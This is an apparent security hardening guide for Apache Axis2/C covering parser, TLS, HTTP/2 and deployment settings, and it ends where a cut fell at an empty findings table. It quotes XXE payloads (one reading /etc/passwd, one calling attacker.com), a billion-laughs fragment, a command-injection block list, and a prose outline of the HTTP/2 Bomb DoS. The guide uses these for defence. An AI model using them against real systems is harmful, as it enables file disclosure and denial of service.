# Apache Axis2/C Security Guide

This document provides security guidelines and best practices for deploying
and developing with Apache Axis2/C.

**Jira Reference:** [AXIS2C-1708](https://issues.apache.org/jira/browse/AXIS2C-1708) - Security hardening initiative tracking the methodology, planning, and progress of the security improvements documented here.

## XML Parser Security

### Recommended Parser Configuration

Axis2/C supports two XML parsers:

1. **Guththila (default)** - The recommended parser for production use
2. **libxml2** - Alternative parser with additional features

#### Guththila Parser (Default)

Guththila is inherently secure against XXE (XML External Entity) attacks because
it:
- Does not process external entities
- Does not load external DTDs
- Drops all unknown entity references

No additional configuration is needed for XXE protection with Guththila.

#### libxml2 Parser

When building with `--enable-libxml2`, the following security measures are
automatically applied:

**Parse Options:**
- **XML_PARSE_NOENT**: Substitutes entities (libxml2 2.9+ has built-in expansion limits)
- **XML_PARSE_NONET**: Forbids network access for external entities
- **XML_PARSE_NOXINCNODE**: Prevents XInclude processing

**Runtime Limits:**
- **AXIS2_XML_MAX_DEPTH (256)**: Maximum element nesting depth
- **AXIS2_XML_MAX_ATTRIBUTES (256)**: Maximum attributes per element
- **AXIS2_XML_MAX_NAMESPACES (64)**: Maximum namespace declarations per element

**Global Protections:**
- Custom external entity loader that blocks ALL external entity resolution
- This provides defense-in-depth even if parse options are bypassed

These measures prevent:
- Local file disclosure via `file://` URLs (XXE)
- Server-Side Request Forgery (SSRF) via `http://` URLs
- Denial of Service via exponential entity expansion (billion laughs)
- Stack exhaustion via deeply nested XML
- Memory exhaustion via excessive attributes

### XXE Attack Prevention

XXE (XML External Entity) attacks can occur when XML input containing external
entity references is processed unsafely. Axis2/C protects against these attacks
in both supported parsers.

**Attack vectors blocked:**

```xml
<!-- Local file inclusion (blocked) -->
<!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root>&xxe;</root>

<!-- Remote file inclusion (blocked) -->
<!DOCTYPE root [<!ENTITY xxe SYSTEM "http://attacker.com/data">]>
<root>&xxe;</root>

<!-- Billion laughs DoS (mitigated) -->
<!DOCTYPE lolz [
  <!ENTITY lol "lol">
  <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;">
  ...
]>
```

## SSL/TLS Security

### Protocol Configuration

Axis2/C SSL transport is configured with modern security defaults:

1. **TLS 1.2+ required** - TLS 1.0 and TLS 1.1 are disabled (RFC 8996 deprecation)
2. **SSLv2 and SSLv3 disabled** - Prevents POODLE (CVE-2014-3566) and DROWN (CVE-2016-0800)
3. **Compression disabled** - Prevents CRIME attack (CVE-2012-4929)
4. **Strong cipher suites** - AEAD ciphers only (GCM, ChaCha20) with forward secrecy
5. **Hostname validation** - Certificate CN/SAN fields verified against target host

### Cipher Suite Configuration

The following cipher suites are preferred (in order):
- `ECDHE+AESGCM` - ECDHE key exchange with AES-GCM
- `DHE+AESGCM` - DHE key exchange with AES-GCM
- `ECDHE+CHACHA20` - ECDHE with ChaCha20-Poly1305
- `DHE+CHACHA20` - DHE with ChaCha20-Poly1305

Excluded cipher suites: NULL, EXPORT, DES, 3DES, RC4, MD5, PSK, SRP, DSS, SEED, IDEA

### Disabled Protocols and CVEs Addressed

| Protocol | Status | CVEs Addressed |
|----------|--------|----------------|
| SSLv2 | Disabled | DROWN (CVE-2016-0800), many others |
| SSLv3 | Disabled | POODLE (CVE-2014-3566) |
| TLS 1.0 | Disabled | BEAST (CVE-2011-3389), Lucky13 (CVE-2013-0169) |
| TLS 1.1 | Disabled | Various CBC weaknesses, RFC 8996 deprecation |
| TLS 1.2+ | Enabled | Modern, secure |

### Certificate Validation

SSL hostname validation is enabled by default (AXIS2C-1700). The client will
verify that the server's certificate matches the hostname being connected to.

To ensure proper certificate validation:

1. Provide a valid CA certificate file via the `SERVER_CERT` transport parameter
2. Ensure server certificates include the correct hostname in CN or SAN fields

### Recommended axis2.xml SSL Configuration

```xml
<transportSender name="https" class="axis2_http_sender">
    <parameter name="PROTOCOL">https</parameter>
    <parameter name="SERVER_CERT">/path/to/ca-bundle.crt</parameter>
</transportSender>
```

## HTTP Authentication

Axis2/C supports HTTP authentication schemes for securing web service communications.

### Supported Schemes

| Scheme | Status | Security Level | Use Case |
|--------|--------|----------------|----------|
| Basic | Supported | Low | Internal networks with TLS only |
| Digest | Supported | Medium | When Basic is insufficient |

### Security Considerations

1. **Basic Authentication**: Credentials are Base64-encoded (not encrypted).
   **Always use with TLS** to prevent credential interception.

2. **Digest Authentication**: More secure than Basic as passwords are hashed,
   but vulnerable to man-in-the-middle without TLS.

### Basic/Digest Configuration Example

```xml
<transportSender name="https" class="axis2_http_sender">
    <parameter name="PROTOCOL">https</parameter>
    <parameter name="HTTP_AUTH_TYPE">Basic</parameter>
    <parameter name="HTTP_AUTH_USERNAME">user</parameter>
    <parameter name="HTTP_AUTH_PASSWORD">password</parameter>
</transportSender>
```

### Proxy Authentication

For HTTPS connections through a proxy (CONNECT tunneling):

```xml
<parameter name="PROXY_HOST">proxy.example.com</parameter>
<parameter name="PROXY_PORT">8080</parameter>
<parameter name="PROXY_AUTH_TYPE">Basic</parameter>
<parameter name="PROXY_AUTH_USERNAME">proxyuser</parameter>
<parameter name="PROXY_AUTH_PASSWORD">proxypass</parameter>
```

**Warning:** Avoid storing credentials in axis2.xml. Use environment variables
or a secrets manager where possible.

## Input Validation Guidelines

### For Service Developers

When developing Axis2/C services, follow these guidelines:

1. **Validate all input data** before processing
2. **Use parameterized queries** when interacting with databases
3. **Sanitize output** to prevent XSS in any web-facing responses
4. **Implement rate limiting** for public-facing services
5. **Log security events** (failed auth, invalid input, etc.)

### Buffer Safety

Axis2/C uses careful buffer management, but service developers should:

- Use `snprintf()` instead of `sprintf()` for formatted output
- Always validate buffer sizes before copying data
- Use `strncpy()` or `axutil_strdup()` for string operations
- Check return values from memory allocation

### Example: Safe String Handling

```c
/* Safe: Using snprintf with size limit */
char buffer[256];
snprintf(buffer, sizeof(buffer), "Value: %s", user_input);

/* Safe: Using axutil_strdup for heap allocation */
axis2_char_t *safe_copy = axutil_strdup(env, user_input);
if (!safe_copy) {
    /* Handle allocation failure */
}
```

## SOAP Fault Handling

### Information Disclosure Prevention

SOAP faults may contain sensitive information. Follow these guidelines:

1. **Production environments**: Configure minimal fault details
2. **Log detailed errors server-side** rather than returning them to clients
3. **Use generic error messages** for authentication/authorization failures
4. **Never include stack traces** in production fault responses

### Fault Configuration

In `axis2.xml`, configure fault handling:

```xml
<parameter name="sendStacktraceDetailsWithFaults">false</parameter>
```

## HTTP/2 and JSON Security (Axis2/C 2.0)

Axis2/C 2.0 introduces HTTP/2 support with pure JSON processing, bypassing
the traditional SOAP/XML pipeline. This section covers security considerations
specific to HTTP/2 JSON mode.

### JSON Parser Security

Axis2/C uses the [json-c](https://github.com/json-c/json-c) library for JSON
processing. The following security measures are implemented:

#### Nesting Depth Limits

To prevent stack exhaustion attacks (similar to CVE-2024-57699 in json-smart):

```c
/* Default: 64 levels of nesting */
#define AXIS2_JSON_MAX_DEPTH 64
```

Deeply nested JSON like `{"a":{"a":{"a":...}}}` beyond this limit is rejected.

#### Payload Size Limits

To prevent memory exhaustion and mitigate CVE-2020-12762 (integer overflow
in json-c):

```c
/* Default: 10 MB maximum payload */
#define AXIS2_JSON_MAX_PAYLOAD_SIZE (10 * 1024 * 1024)
```

Override these limits at compile time if your services require larger payloads:

```bash
CFLAGS="-DAXIS2_JSON_MAX_DEPTH=128 -DAXIS2_JSON_MAX_PAYLOAD_SIZE=52428800" ./configure ...
```

### Known json-c Vulnerabilities

| CVE | Description | Status |
|-----|-------------|--------|
| CVE-2020-12762 | Integer overflow with large JSON | Mitigated via payload size limit |

**Recommendation:** Use json-c 0.18 or later (0.19 is current as of 2026-06-27).

### Apache httpd Security (mod_axis2)

When deploying Axis2/C with Apache httpd, keep httpd updated to address:

| CVE | Description | Fixed In |
|-----|-------------|----------|
| CVE-2024-40725 | Source code disclosure | 2.4.62 |
| CVE-2024-40898 | SSRF on Windows | 2.4.62 |
| CVE-2024-38476 | Information disclosure/SSRF | 2.4.60 |
| CVE-2026-23918 | HTTP/2 double free, possible RCE on early reset | 2.4.67 |
| CVE-2026-48913 | mod_http2 use-after-free when file handles exhausted | 2.4.68 |
| CVE-2026-49975 | HTTP/2 Bomb DoS (HPACK indexed-reference bomb + zero-window stall) | httpd 2.4.68 / mod_http2 2.0.41 |
| CVE-2026-119618 | mod_http2 heap corruption and RCE in `assign_headers` (critical) | 2.4.71 |
| CVE-2026-137827 | mod_http2 RCE via host name lookups (critical) | 2.4.72 |
| CVE-2026-138782 | mod_http2 method pseudo-header NULL pointer dereference | 2.4.72 |
| CVE-2026-141404 | mod_http2 assertion in stream setup | 2.4.72 |

**Recommendation:** Use **Apache httpd 2.4.72 or later** (released 2026-12-09).
2.4.71 and 2.4.72 each close a critical `mod_http2` remote code execution flaw
(**CVE-2026-119618**, **CVE-2026-137827**) that earlier releases, 2.4.68 included,
are exposed to. 2.4.68 was the first packaged 2.4.x release to close
**CVE-2026-49975** (the HTTP/2 Bomb), and it also fixes the HTTP/2 double-free **CVE-2026-23918** (2.4.67) and the
mod_http2 use-after-free **CVE-2026-48913** — all reachable when `mod_http2` +
`Protocols h2` are enabled. The earlier build-from-source path for the standalone
`mod_http2` 2.0.41 release is now only a fallback for platforms without 2.4.68
packages — see "HTTP/2 Bomb (CVE-2026-49975)" below. If you cannot upgrade and do
not need HTTP/2, disable it with `Protocols http/1.1`.

### Android/Kanaha Secure IPC Pattern

For Android deployments (like the Kanaha camera control example), follow
these security practices:

#### NEVER Use system() for IPC

```c
/* DANGEROUS - Command injection vulnerability */
system(intent_command);  /* DON'T DO THIS */

/* SAFE - Use fork()/execvp() */
pid_t pid = fork();
if (pid == 0) {
    char *args[] = {"am", "broadcast", "--user", "0", "-n", ...};
    execvp("am", args);
    _exit(1);
}
```

#### Input Validation

Implement defense-in-depth with both Java and C validation:

```java
// Java SecurityValidator (from Kanaha pattern)
public class SecurityValidator {
    private static final String[] PATH_TRAVERSAL = {"..", "//", "\\"};
    private static final String[] INJECTION = {"$(", "`", ";", "|", "&"};

    public static String validate(String input, String paramName) {
        if (input == null || input.isEmpty()) return null;
        String lower = input.toLowerCase();

        for (String pattern : PATH_TRAVERSAL) {
            if (lower.contains(pattern)) return "path traversal";
        }
        for (String pattern : INJECTION) {
            if (lower.contains(pattern)) return "injection attempt";
        }
        if (!input.matches("^[a-zA-Z0-9_\\-\\.\\*]+$")) {
            return "invalid characters";
        }
        return null;  // Valid
    }
}
```

```c
/* C-side validation (defense in depth) */
if (params->pattern && strstr(params->pattern, "..")) {
    AXIS2_LOG_ERROR(env->log, AXIS2_LOG_SI,
        "Security: path traversal detected in pattern");
    return AXIS2_FAILURE;
}
```

### HTTP/2 Specific Considerations

1. **HPACK Header Compression**: HTTP/2 uses HPACK for header compression.
   nghttp2 1.61.0+ (the recommended floor) bounds the classic decoded-size bomb (a
   large value referenced many times), the rapid-reset attack (CVE-2023-44487, since
   1.50.0), and the unbounded CONTINUATION-frame flood (CVE-2024-28182, fixed in
   1.61.0). It does **not**, by itself, stop CVE-2026-49975 (the "HTTP/2 Bomb"): that variant
   keeps each header nearly empty and amplifies via the *per-entry bookkeeping*
   the HTTP server allocates around each decoded field, so the decoded-size
   limit never fires. The fix lives in the terminating server (e.g. mod_http2
   2.0.41), which must cap the **number** of header fields — counting each
   Cookie crumb — independently of their total size. See "HTTP/2 Bomb
   (CVE-2026-49975)" below.

2. **Stream Multiplexing**: HTTP/2 multiplexes multiple requests over a single
   TCP connection. This means multiple concurrent requests from different clients
   or contexts may share connection state. Service implementations should:
   - Avoid storing request-specific data in connection-level structures
   - Ensure thread-safe access to any shared resources
   - Not assume one-request-per-connection isolation (as in HTTP/1.1)
   - Be aware that a slow or resource-intensive request could affect other
     streams on the same connection

## Transport Limits and DoS Protection

### Built-in Size Limits

Axis2/C enforces several size limits to prevent denial-of-service attacks:

| Limit | Default | Compile-time Override |
|-------|---------|----------------------|
| HTTP header buffer | 4 KB | `AXIS2_HTTP_HEADER_LENGTH` |
| HTTP status line | 512 bytes | `AXIS2_HTTP_STATUS_LINE_LENGTH` |
| Chunked transfer max | 100 MB | `AXIS2_CHUNKED_CONTENT_LENGTH` |
| JSON payload max | 10 MB | `AXIS2_JSON_MAX_PAYLOAD_SIZE` |
| JSON nesting depth | 64 levels | `AXIS2_JSON_MAX_DEPTH` |

Override at compile time:

```bash
CFLAGS="-DAXIS2_JSON_MAX_PAYLOAD_SIZE=1048576" ./configure ...  # 1MB limit
```

### Timeout Configuration

Configure socket timeouts to prevent slowloris-style attacks:

```c
/* In code - set read timeout in milliseconds */
axis2_http_socket_read_timeout = 30000;  /* 30 seconds */
```

### Connection Limits

When deploying behind Apache httpd with mod_axis2:

```apache
# In httpd.conf
MaxRequestWorkers 150
Timeout 60
KeepAliveTimeout 5
MaxKeepAliveRequests 100
LimitRequestBody 10485760  # 10MB
LimitRequestFields 50      # NOTE: does NOT count HTTP/2 Cookie crumbs before
                           # mod_http2 2.0.41 — see CVE-2026-49975 below
LimitRequestFieldSize 4094 # caps merged Cookie size -> bounds per-stream crumbs
```

### HTTP/2 Bomb (CVE-2026-49975)

When `mod_http2` is loaded and `Protocols h2` is enabled, Apache httpd (and the
other major HTTP/2 terminators: nginx < 1.29.8, IIS, Envoy, Cloudflare Pingora)
is exposed to the "HTTP/2 Bomb" remote DoS. It chains two known techniques:

- **HPACK indexed-reference bomb** — seed the HPACK dynamic table with one entry,
  then emit thousands of 1-byte indexed references to it. Each reference costs
  the attacker one wire byte and the server a full per-field allocation. The new
  twist: the header is nearly empty, so the amplification comes from the
  server's per-entry *bookkeeping*, and the "max decoded header size" limit never
  fires. For servers that cap the header-field *count*, splitting the request
  Cookie into one crumb per field (RFC 9113 §8.2.3) bypasses the count, because
  these servers were not counting crumbs.
- **Zero-window flow-control stall** — advertise a zero-byte window so the server
  can never finish its response, then drip 1-byte `WINDOW_UPDATE` frames to keep
  resetting the send timeout, pinning every allocation for as long as the
  server's timeout allows. The amplification is only half the attack; the *hold*
  is what turns a modest ratio into an out-of-memory condition.

A single client can pin tens of GB of RSS in seconds against an unpatched server.

**Mitigations (in order of preference):**

1. **Patch:** Upgrade to **Apache httpd 2.4.68+** (released 2026-06-08) — the first
   packaged 2.4.x release that makes Cookie crumbs count against
   `LimitRequestFields` (the `mod_http2` 2.0.41 fix). Distribution packages are the
   simplest path. If your platform has no 2.4.68 package yet, build httpd from
   source with `mod_http2` 2.0.41+ — see
   [Compiling Apache httpd from Source with HTTP/2 Support](userguide/json-httpd-h2-userguide.md#compiling-apache-httpd-from-source-with-http2-support)
   in the HTTP/2 user guide.
2. **Disable HTTP/2** if it is not essential: `Protocols http/1.1`.
3. **Bound the blast radius** if you must keep HTTP/2 on an unpatched build:
   lower `LimitRequestFieldSize` (caps the merged Cookie, and thus the crumb
   count per stream — partial only, since the attacker multiplies across streams
   and connections), reduce `H2MaxSessionStreams`, lower `H2StreamMaxMemSize`
   (the dominant per-stalled-stream memory knob), and shorten `H2StreamTimeout`
   so a stalled stream cannot be held for minutes.
4. **OS backstop:** cap per-worker memory (systemd `MemoryMax=`, a cgroup, or
   `ulimit -v`) so a bombed worker is OOM-killed and respawned before it drags
   the host into swap.

> A reference-hardened `httpd.conf` with these limits applied is in
> `docs/userguide/httpd.conf`.

**Note on application servers:** the Axis2/C `mod_axis2` handler runs *behind*
httpd and never sees raw HTTP/2 frames — httpd terminates HTTP/2 before dispatch,
so the fix belongs at the httpd layer, not in Axis2/C. (For comparison, an
Axis2/**Java** deployment on WildFly/Undertow terminates HTTP/2 in the container,
whose HPACK parser already caps the header-field count — default `max-headers`
200, counting each Cookie crumb — and so is not exposed to this specific bypass.)

## Build Hardening

### Recommended Compiler Flags

For production deployments, build Axis2/C with security hardening flags:

```bash
CFLAGS="-fstack-protector-strong -D_FORTIFY_SOURCE=2 -fPIE" \
LDFLAGS="-pie -Wl,-z,relro,-z,now" \
./configure [options]
```

| Flag | Protection |
|------|------------|
| `-fstack-protector-strong` | Stack buffer overflow detection |
| `-D_FORTIFY_SOURCE=2` | Runtime buffer overflow checks for string/memory functions |
| `-fPIE -pie` | Full ASLR for executables |
| `-Wl,-z,relro,-z,now` | Full RELRO - protects GOT from overwrites |

`-Wformat-security` is no longer listed here because configure adds it to
`CFLAGS` for every GCC build. Passing it again is harmless, but leaving it out
of a production `CFLAGS` no longer loses the check.

### Development Builds with AddressSanitizer

For development and testing, enable AddressSanitizer to detect memory errors:

```bash
./configure --enable-asan [other options]
make
```

This detects:
- Use-after-free
- Buffer overflows (stack, heap, global)
- Memory leaks
- Double-free

**Note:** Do not use `--enable-asan` in production - it adds significant overhead.

### Debug Logging

The `--enable-trace` flag enables verbose debug logging. **Never enable in production**
as it may log sensitive data including message contents.

## Deployment Hardening

### Principle of Least Privilege

1. **Run as non-root**: Create a dedicated service account
   ```bash
   useradd -r -s /bin/false axis2
   chown -R axis2:axis2 /usr/local/axis2c
   ```

2. **File permissions**:
   ```bash
   chmod 640 /usr/local/axis2c/axis2.xml      # Config readable by service only
   chmod 600 /path/to/server.key               # Private keys owner-only
   chmod 644 /path/to/ca-bundle.crt           # CA certs world-readable OK
   chmod 750 /usr/local/axis2c/logs           # Logs directory
   ```

### Network Binding

By default, the standalone server binds to all interfaces (0.0.0.0).
For internal services, bind to localhost only:

```bash
./axis2_http_server -p 8080 -i 127.0.0.1
```

### Reverse Proxy Deployment

For internet-facing deployments, place Axis2/C behind a reverse proxy:

```
[Internet] → [nginx/Apache] → [Axis2/C on localhost]
```

Benefits:
- TLS termination at the proxy
- Rate limiting and WAF rules
- Request filtering
- Connection limits

Example nginx configuration:

```nginx
location /axis2/ {
    proxy_pass http://127.0.0.1:8080/;
    proxy_set_header Host $host;
    proxy_set_header X-Real-IP $remote_addr;

    # Rate limiting
    limit_req zone=axis2_limit burst=20 nodelay;

    # Size limits
    client_max_body_size 10m;
}
```

### Reference Implementation

For a working example of these security patterns applied to an Android camera
control system, see the [Kanaha](https://github.com/robertlazarski/kanaha) project's security documentation:

- [Kanaha SECURITY.md](https://github.com/robertlazarski/kanaha/blob/main/docs/SECURITY.md) -
  mTLS configuration, audit logging, Apache httpd hardening, user-agent filtering,
  certificate revocation procedures

**Note:** [Kanaha](https://github.com/robertlazarski/kanaha) is an independent project (GPLv3 licensed due to OpenCamera
dependency) and is not affiliated with Apache Software Foundation. It demonstrates
production deployment patterns for the CameraControlService sample in
`samples/user_guide/camera-control-service/`.

## Logging Security

### What to Log

- Authentication failures (username, source IP, timestamp)
- Authorization failures
- Invalid input attempts
- Service errors (without sensitive details)
- Connection anomalies

### What NOT to Log

**Never log these values:**
- Passwords or authentication tokens
- Credit card numbers or PII
- Full SOAP message bodies in production
- Private keys or certificates

### Log Injection Prevention

If logging user-supplied data, sanitize newlines and control characters:

```c
/* Remove newlines to prevent log injection */
char *sanitized = axutil_strdup(env, user_input);
for (char *p = sanitized; *p; p++) {
    if (*p == '\n' || *p == '\r') *p = ' ';
}
AXIS2_LOG_INFO(env->log, AXIS2_LOG_SI, "User input: %s", sanitized);
```

### Trace Mode Warning

Building with `--enable-trace` enables verbose logging that may include
message contents. **This flag must never be used in production builds.**

## Dependency Security

### Minimum Secure Versions

| Dependency | Minimum Version | Critical CVEs Addressed |
|------------|-----------------|------------------------|
| OpenSSL | 3.5.9+ (3.5 LTS) | September 2026 batch (CVE-2026-54873/72897/84784, fixed 3.5.9 / 3.6.5 / 4.0.3 — 3.0 not affected; CVE-2026-84783, 4.0 only, fixed 4.0.3), June 2026 batch (CVE-2026-34180/34182/45445/45447/7383/9076, fixed 3.0.21 / 3.5.7), CVE-2022-0778 (BN_mod_sqrt DoS), CVE-2021-3449/3450. **1.1.1 (EOL 2023-09-11), 3.0 LTS (EOL 2026-09-07) and 3.2 receive no public fixes and are not supported.** |
| libxml2 | 2.15.4+ | CVE-2026-86140 (`xmlSnprintfElements` stack overflow in DTD validation, fixed 2.15.4 — Axis2/C does not enable DTD validation), CVE-2026-11979 (xmlcatalog CLI stack overflow, fixed 2.15.3), CVE-2024-25062 (use-after-free, fixed 2.11.7/2.12.5/2.13.4), CVE-2020-24977, CVE-2019-20388 |
| json-c | 0.18+ | CVE-2020-12762 (integer overflow); 0.19 is current (2026-06-27) |
| nghttp2 | 1.61.0+ | CVE-2024-28182 (unbounded CONTINUATION-frame DoS, fixed 1.61.0), CVE-2023-44487 (rapid reset) |
| Apache httpd | 2.4.72+ | CVE-2026-137827 (mod_http2 RCE — 2.4.72), CVE-2026-119618 (mod_http2 heap corruption and RCE — 2.4.71), CVE-2026-23918 (HTTP/2 double-free, possible RCE — 2.4.67), CVE-2026-48913 + CVE-2026-49975 (mod_http2 — 2.4.68), CVE-2024-40725, CVE-2024-40898 |
| mod_http2 | shipped in httpd 2.4.68+ (or standalone 2.0.41+) | CVE-2026-49975 (HTTP/2 Bomb) — only if HTTP/2 is enabled |

### Checking Installed Versions

```bash
# OpenSSL
openssl version

# libxml2
pkg-config --modversion libxml-2.0

# json-c
pkg-config --modversion json-c

# nghttp2
pkg-config --modversion libnghttp2
```

### Supply Chain Security

- Verify package checksums when downloading dependencies
- Use distribution packages where possible (apt, yum) for automatic security updates
- Subscribe to security mailing lists for critical dependencies

### CVE Monitoring (Library Responsibility)

Axis2/C maintains a **monthly CVE checker** via GitHub Actions (`.github/workflows/cve-check.yml`) that:

1. Queries NVD for CVEs affecting Axis2/C dependencies
2. Publishes the report to the workflow run's job summary and uploads it as a
   build artifact (GitHub Issues are disabled on Apache repositories, so no issue
   is opened — maintainers review the run summary)
3. Triggers updates to the minimum versions table above

**Responsibility Chain:**

```
┌─────────────────────────────────────────────────────────────┐
│  Axis2/C (Library) - This Repository                        │
│  ─────────────────────────────────────────                  │
│  • Monthly CVE checker monitors dependencies                │
│  • Maintainers update SECURITY.md minimum versions          │
│  • Advisory: "Use OpenSSL 3.2.1+ for CVE-XXXX"              │
│                          │                                  │
│                          ▼                                  │
│  All downstream applications see the advisory               │
└─────────────────────────────────────────────────────────────┘
                           │
                           ▼
┌─────────────────────────────────────────────────────────────┐
│  Downstream Applications (e.g., Kanaha)                     │
│  ─────────────────────────────────────                      │
│  • OWASP Dependency-Check scans actual build artifacts      │
│  • CI fails if critical CVEs exist in shipped binaries      │
│  • Developers rebuild deps and release patched versions     │
└─────────────────────────────────────────────────────────────┘
```

**Why this model:**
- Axis2/C is distributed as source code (no binaries since 2009)
- Library maintainers track CVEs and advise minimum versions
- Application maintainers (who ship binaries) act on CVE findings
- Separation of "awareness" (library) from "action" (application)

## WS-Security (Rampart)

Axis2/C supports WS-Security through the Apache Rampart/C module, which provides:

- XML Signature (signing SOAP messages)
- XML Encryption (encrypting SOAP messages)
- Username Token authentication
- SAML token support
- Security policy enforcement

Rampart/C is a separate project. See:
https://axis.apache.org/axis2/c/rampart/

**Note:** XML Signature is vulnerable to signature wrapping attacks if not
properly configured. Ensure you validate the signed elements match the
elements being processed.

## Security Checklist

Before deploying Axis2/C in production:

### Core Security
- [ ] Use Guththila parser (default) or verify libxml2 security flags
- [ ] Configure SSL/TLS with valid certificates
- [ ] Disable SSL compression and weak protocols
- [ ] Enable hostname validation
- [ ] Implement input validation in all services
- [ ] Configure appropriate logging
- [ ] Disable stack traces in SOAP faults
- [ ] Apply principle of least privilege to service accounts
- [ ] Keep Axis2/C and dependencies updated

### Build & Deployment
- [ ] Build with hardening flags (-fstack-protector-strong, -D_FORTIFY_SOURCE=2, etc.)
- [ ] Run as non-root user with minimal permissions
- [ ] Bind to localhost if not internet-facing
- [ ] Place behind reverse proxy for public services
- [ ] Configure appropriate timeout values
- [ ] Verify all dependencies are at minimum secure versions

### HTTP/2 JSON Mode (Axis2/C 2.0)
- [ ] Use json-c 0.18 or later
- [ ] Verify JSON depth and payload limits are appropriate for your services
- [ ] Update Apache httpd to 2.4.68 or later
- [ ] Use nghttp2 1.61.0 or later
- [ ] Implement input validation for all JSON fields
- [ ] For Android: Use fork()/execvp() instead of system() for IPC

## Reporting Security Issues

To report security vulnerabilities in Apache Axis2/C, please follow the
Apache Security Team guidelines:

https://www.apache.org/security/

Do not report security issues via public GitHub issues or mailing lists.

## References

### XML/SOAP Security
- [OWASP XML External Entity Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html)
- [CWE-611: Improper Restriction of XML External Entity Reference](https://cwe.mitre.org/data/definitions/611.html)

### TLS/SSL Security
- [OWASP Transport Layer Protection Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Transport_Layer_Protection_Cheat_Sheet.html)
- [CWE-295: Improper Certificate Validation](https://cwe.mitre.org/data/definitions/295.html)

### JSON Security
- [json-c Security Vulnerabilities (CVE Details)](https://www.cvedetails.com/vulnerability-list/vendor_id-13247/Json-c-Project.html)
- [CVE-2020-12762: json-c Integer Overflow](https://www.cvedetails.com/cve/CVE-2020-12762/)

### Apache httpd Security
- [Apache HTTP Server 2.4 Vulnerabilities](https://httpd.apache.org/security/vulnerabilities_24.html)
- [Apache HTTP Server Security in 2025 (Stack Watch)](https://stack.watch/product/apache/http-server/)

### HTTP/2 Security
- [nghttp2 Security Advisories](https://github.com/nghttp2/nghttp2/security)
- [HTTP/2 (RFC 7540) Security Considerations](https://datatracker.ietf.org/doc/html/rfc7540#section-10)

## HTTP/2 Penetration Testing

For HTTP/2 JSON web services (Axis2/C 2.0.0+), a dedicated penetration test script is available:

```bash
# Run against deployed services
./test/security/h2_penetration_test.sh https://localhost:8443

# Tests include:
# - Deeply nested JSON (stack exhaustion)
# - Huge string values (memory exhaustion)
# - Malformed JSON variants
# - Integer overflow conditions
# - Concurrent request handling
# - HTTP/2 header overflow
```

### Running with ASAN (Recommended)

Build and deploy services with AddressSanitizer for memory error detection:

```bash
./configure --enable-asan --enable-http2 --enable-json ...
make && make install
```

#### Systemd Configuration for Apache httpd with ASAN

When running Apache httpd (built from source) as a systemd service with ASAN-enabled
Axis2/C modules, add these environment variables to `/etc/systemd/system/apache2-custom.service`:

```ini
[Service]
Environment="LD_PRELOAD=/usr/lib/x86_64-linux-gnu/libasan.so.8"
Environment="ASAN_OPTIONS=detect_leaks=1:log_path=/tmp/asan_apache:abort_on_error=0:halt_on_error=0"
```

Then reload and restart:

```bash
sudo systemctl daemon-reload
sudo systemctl restart apache2-custom.service
```

The ASAN options:
- `detect_leaks=1`: Enable memory leak detection
- `log_path=/tmp/asan_apache`: Write ASAN reports to files (with PID suffix)
- `abort_on_error=0`: Don't abort on first error (log all errors)
- `halt_on_error=0`: Continue execution after errors (for penetration testing)

Check ASAN output after running tests:

```bash
cat /tmp/asan_apache.*
```

### Stress Tests Performed

The following stress tests were performed against BigDataH2Service and FinancialBenchmarkService
with ASAN enabled. All tests passed with no memory errors detected:

#### Input Validation Tests
| Test | BigDataH2Service | FinancialBenchmarkService |
|------|------------------|---------------------------|
| Deeply nested JSON (300 levels) | BLOCKED (HTTP 400) | BLOCKED (HTTP 400) |
| Deeply nested arrays (100 levels) | BLOCKED (HTTP 400) | BLOCKED (HTTP 400) |
| Mixed object/array nesting (150 levels) | BLOCKED (HTTP 400) | BLOCKED (HTTP 400) |
| Malformed JSON (unclosed string) | BLOCKED (HTTP 400) | BLOCKED (HTTP 400) |
| Malformed JSON (unquoted key) | BLOCKED (HTTP 400) | BLOCKED (HTTP 400) |
| Embedded null bytes | BLOCKED (HTTP 400) | BLOCKED (HTTP 400) |

#### Memory Safety Tests
| Test | Result |
|------|--------|
| 10KB field names | Handled safely |
| 1MB string values | Handled safely |
| 1000 unique JSON keys | Handled safely |
| 200x200 covariance matrix (40K elements) | Handled safely |
| Format string specifiers (%s%n) | No vulnerability |
| Path traversal patterns (../) | No file access |

#### Integer Overflow Tests
| Test | Result |
|------|--------|
| INT64_MAX values | Sanitized to defaults |
| INT64_MAX+1 overflow | Sanitized to defaults |
| Negative sizes | Sanitized to defaults |
| n_assets near sqrt(INT_MAX) | Sanitized to defaults |

#### Algorithmic Complexity Tests (DoS Prevention)
| Test | Result |
|------|--------|
| 500-asset matrix (250K operations) | Completed in 0.35s |
| 1000-asset matrix (1M operations) | Completed in 1.36s |
| 10M Monte Carlo simulations | Completed in 2.9s |
| Huge n_assets (999999) | Capped to FINBENCH_MAX_ASSETS |

#### Concurrency Tests
| Test | Result |
|------|--------|
| 100 concurrent BigData requests | All HTTP 200, no race conditions |
| 50 concurrent mixed Financial operations | All HTTP 200, no race conditions |
| Rapid request cancellation (50 requests) | No double-free or use-after-free |

#### Service Limits
| Service | Limit | Value |
|---------|-------|-------|
| FinancialBenchmarkService | Max assets | 2000 |
| FinancialBenchmarkService | Max simulations | 1,000,000 |
| JSON Parser | Max nesting depth | 64 levels |
| JSON Parser | Max payload size | 10 MB (configurable) |

All tests completed with **zero ASAN errors** detected.

## Attack Surface Reduction (Phase 3)

The following deprecated features have been removed to reduce attack surface:

| Feature | Reason for Removal |
|---------|-------------------|
| NTLM Authentication | Security vulnerabilities (pass-the-hash, relay attacks), Microsoft deprecating |
| TCP Transport | Obsolete - HTTP/2 provides multiplexing with full HTTP semantics |
| CGI Transport | Obsolete deployment model, security concerns with CGI execution |
| libcurl HTTP Backend | Redundant with native HTTP client, MTOM broken (AXIS2C-1270) |

### Removed Configure Options
- `--enable-ntlm` / `--enable-heimdal` / `--enable-libntlm`
- `--enable-tcp`
- `--enable-cgi`
- `--enable-libcurl`

## Automated Code Review (Gemini)

Security hardening commits are reviewed using Google Gemini AI for:
- Memory safety issues (buffer overflows, use-after-free)
- Input validation gaps
- SSL/TLS configuration weaknesses
- Error handling issues

### January 2026 Review Findings (All Addressed)

| Severity | File | Issue | Status |
|----------|------|-------|--------|
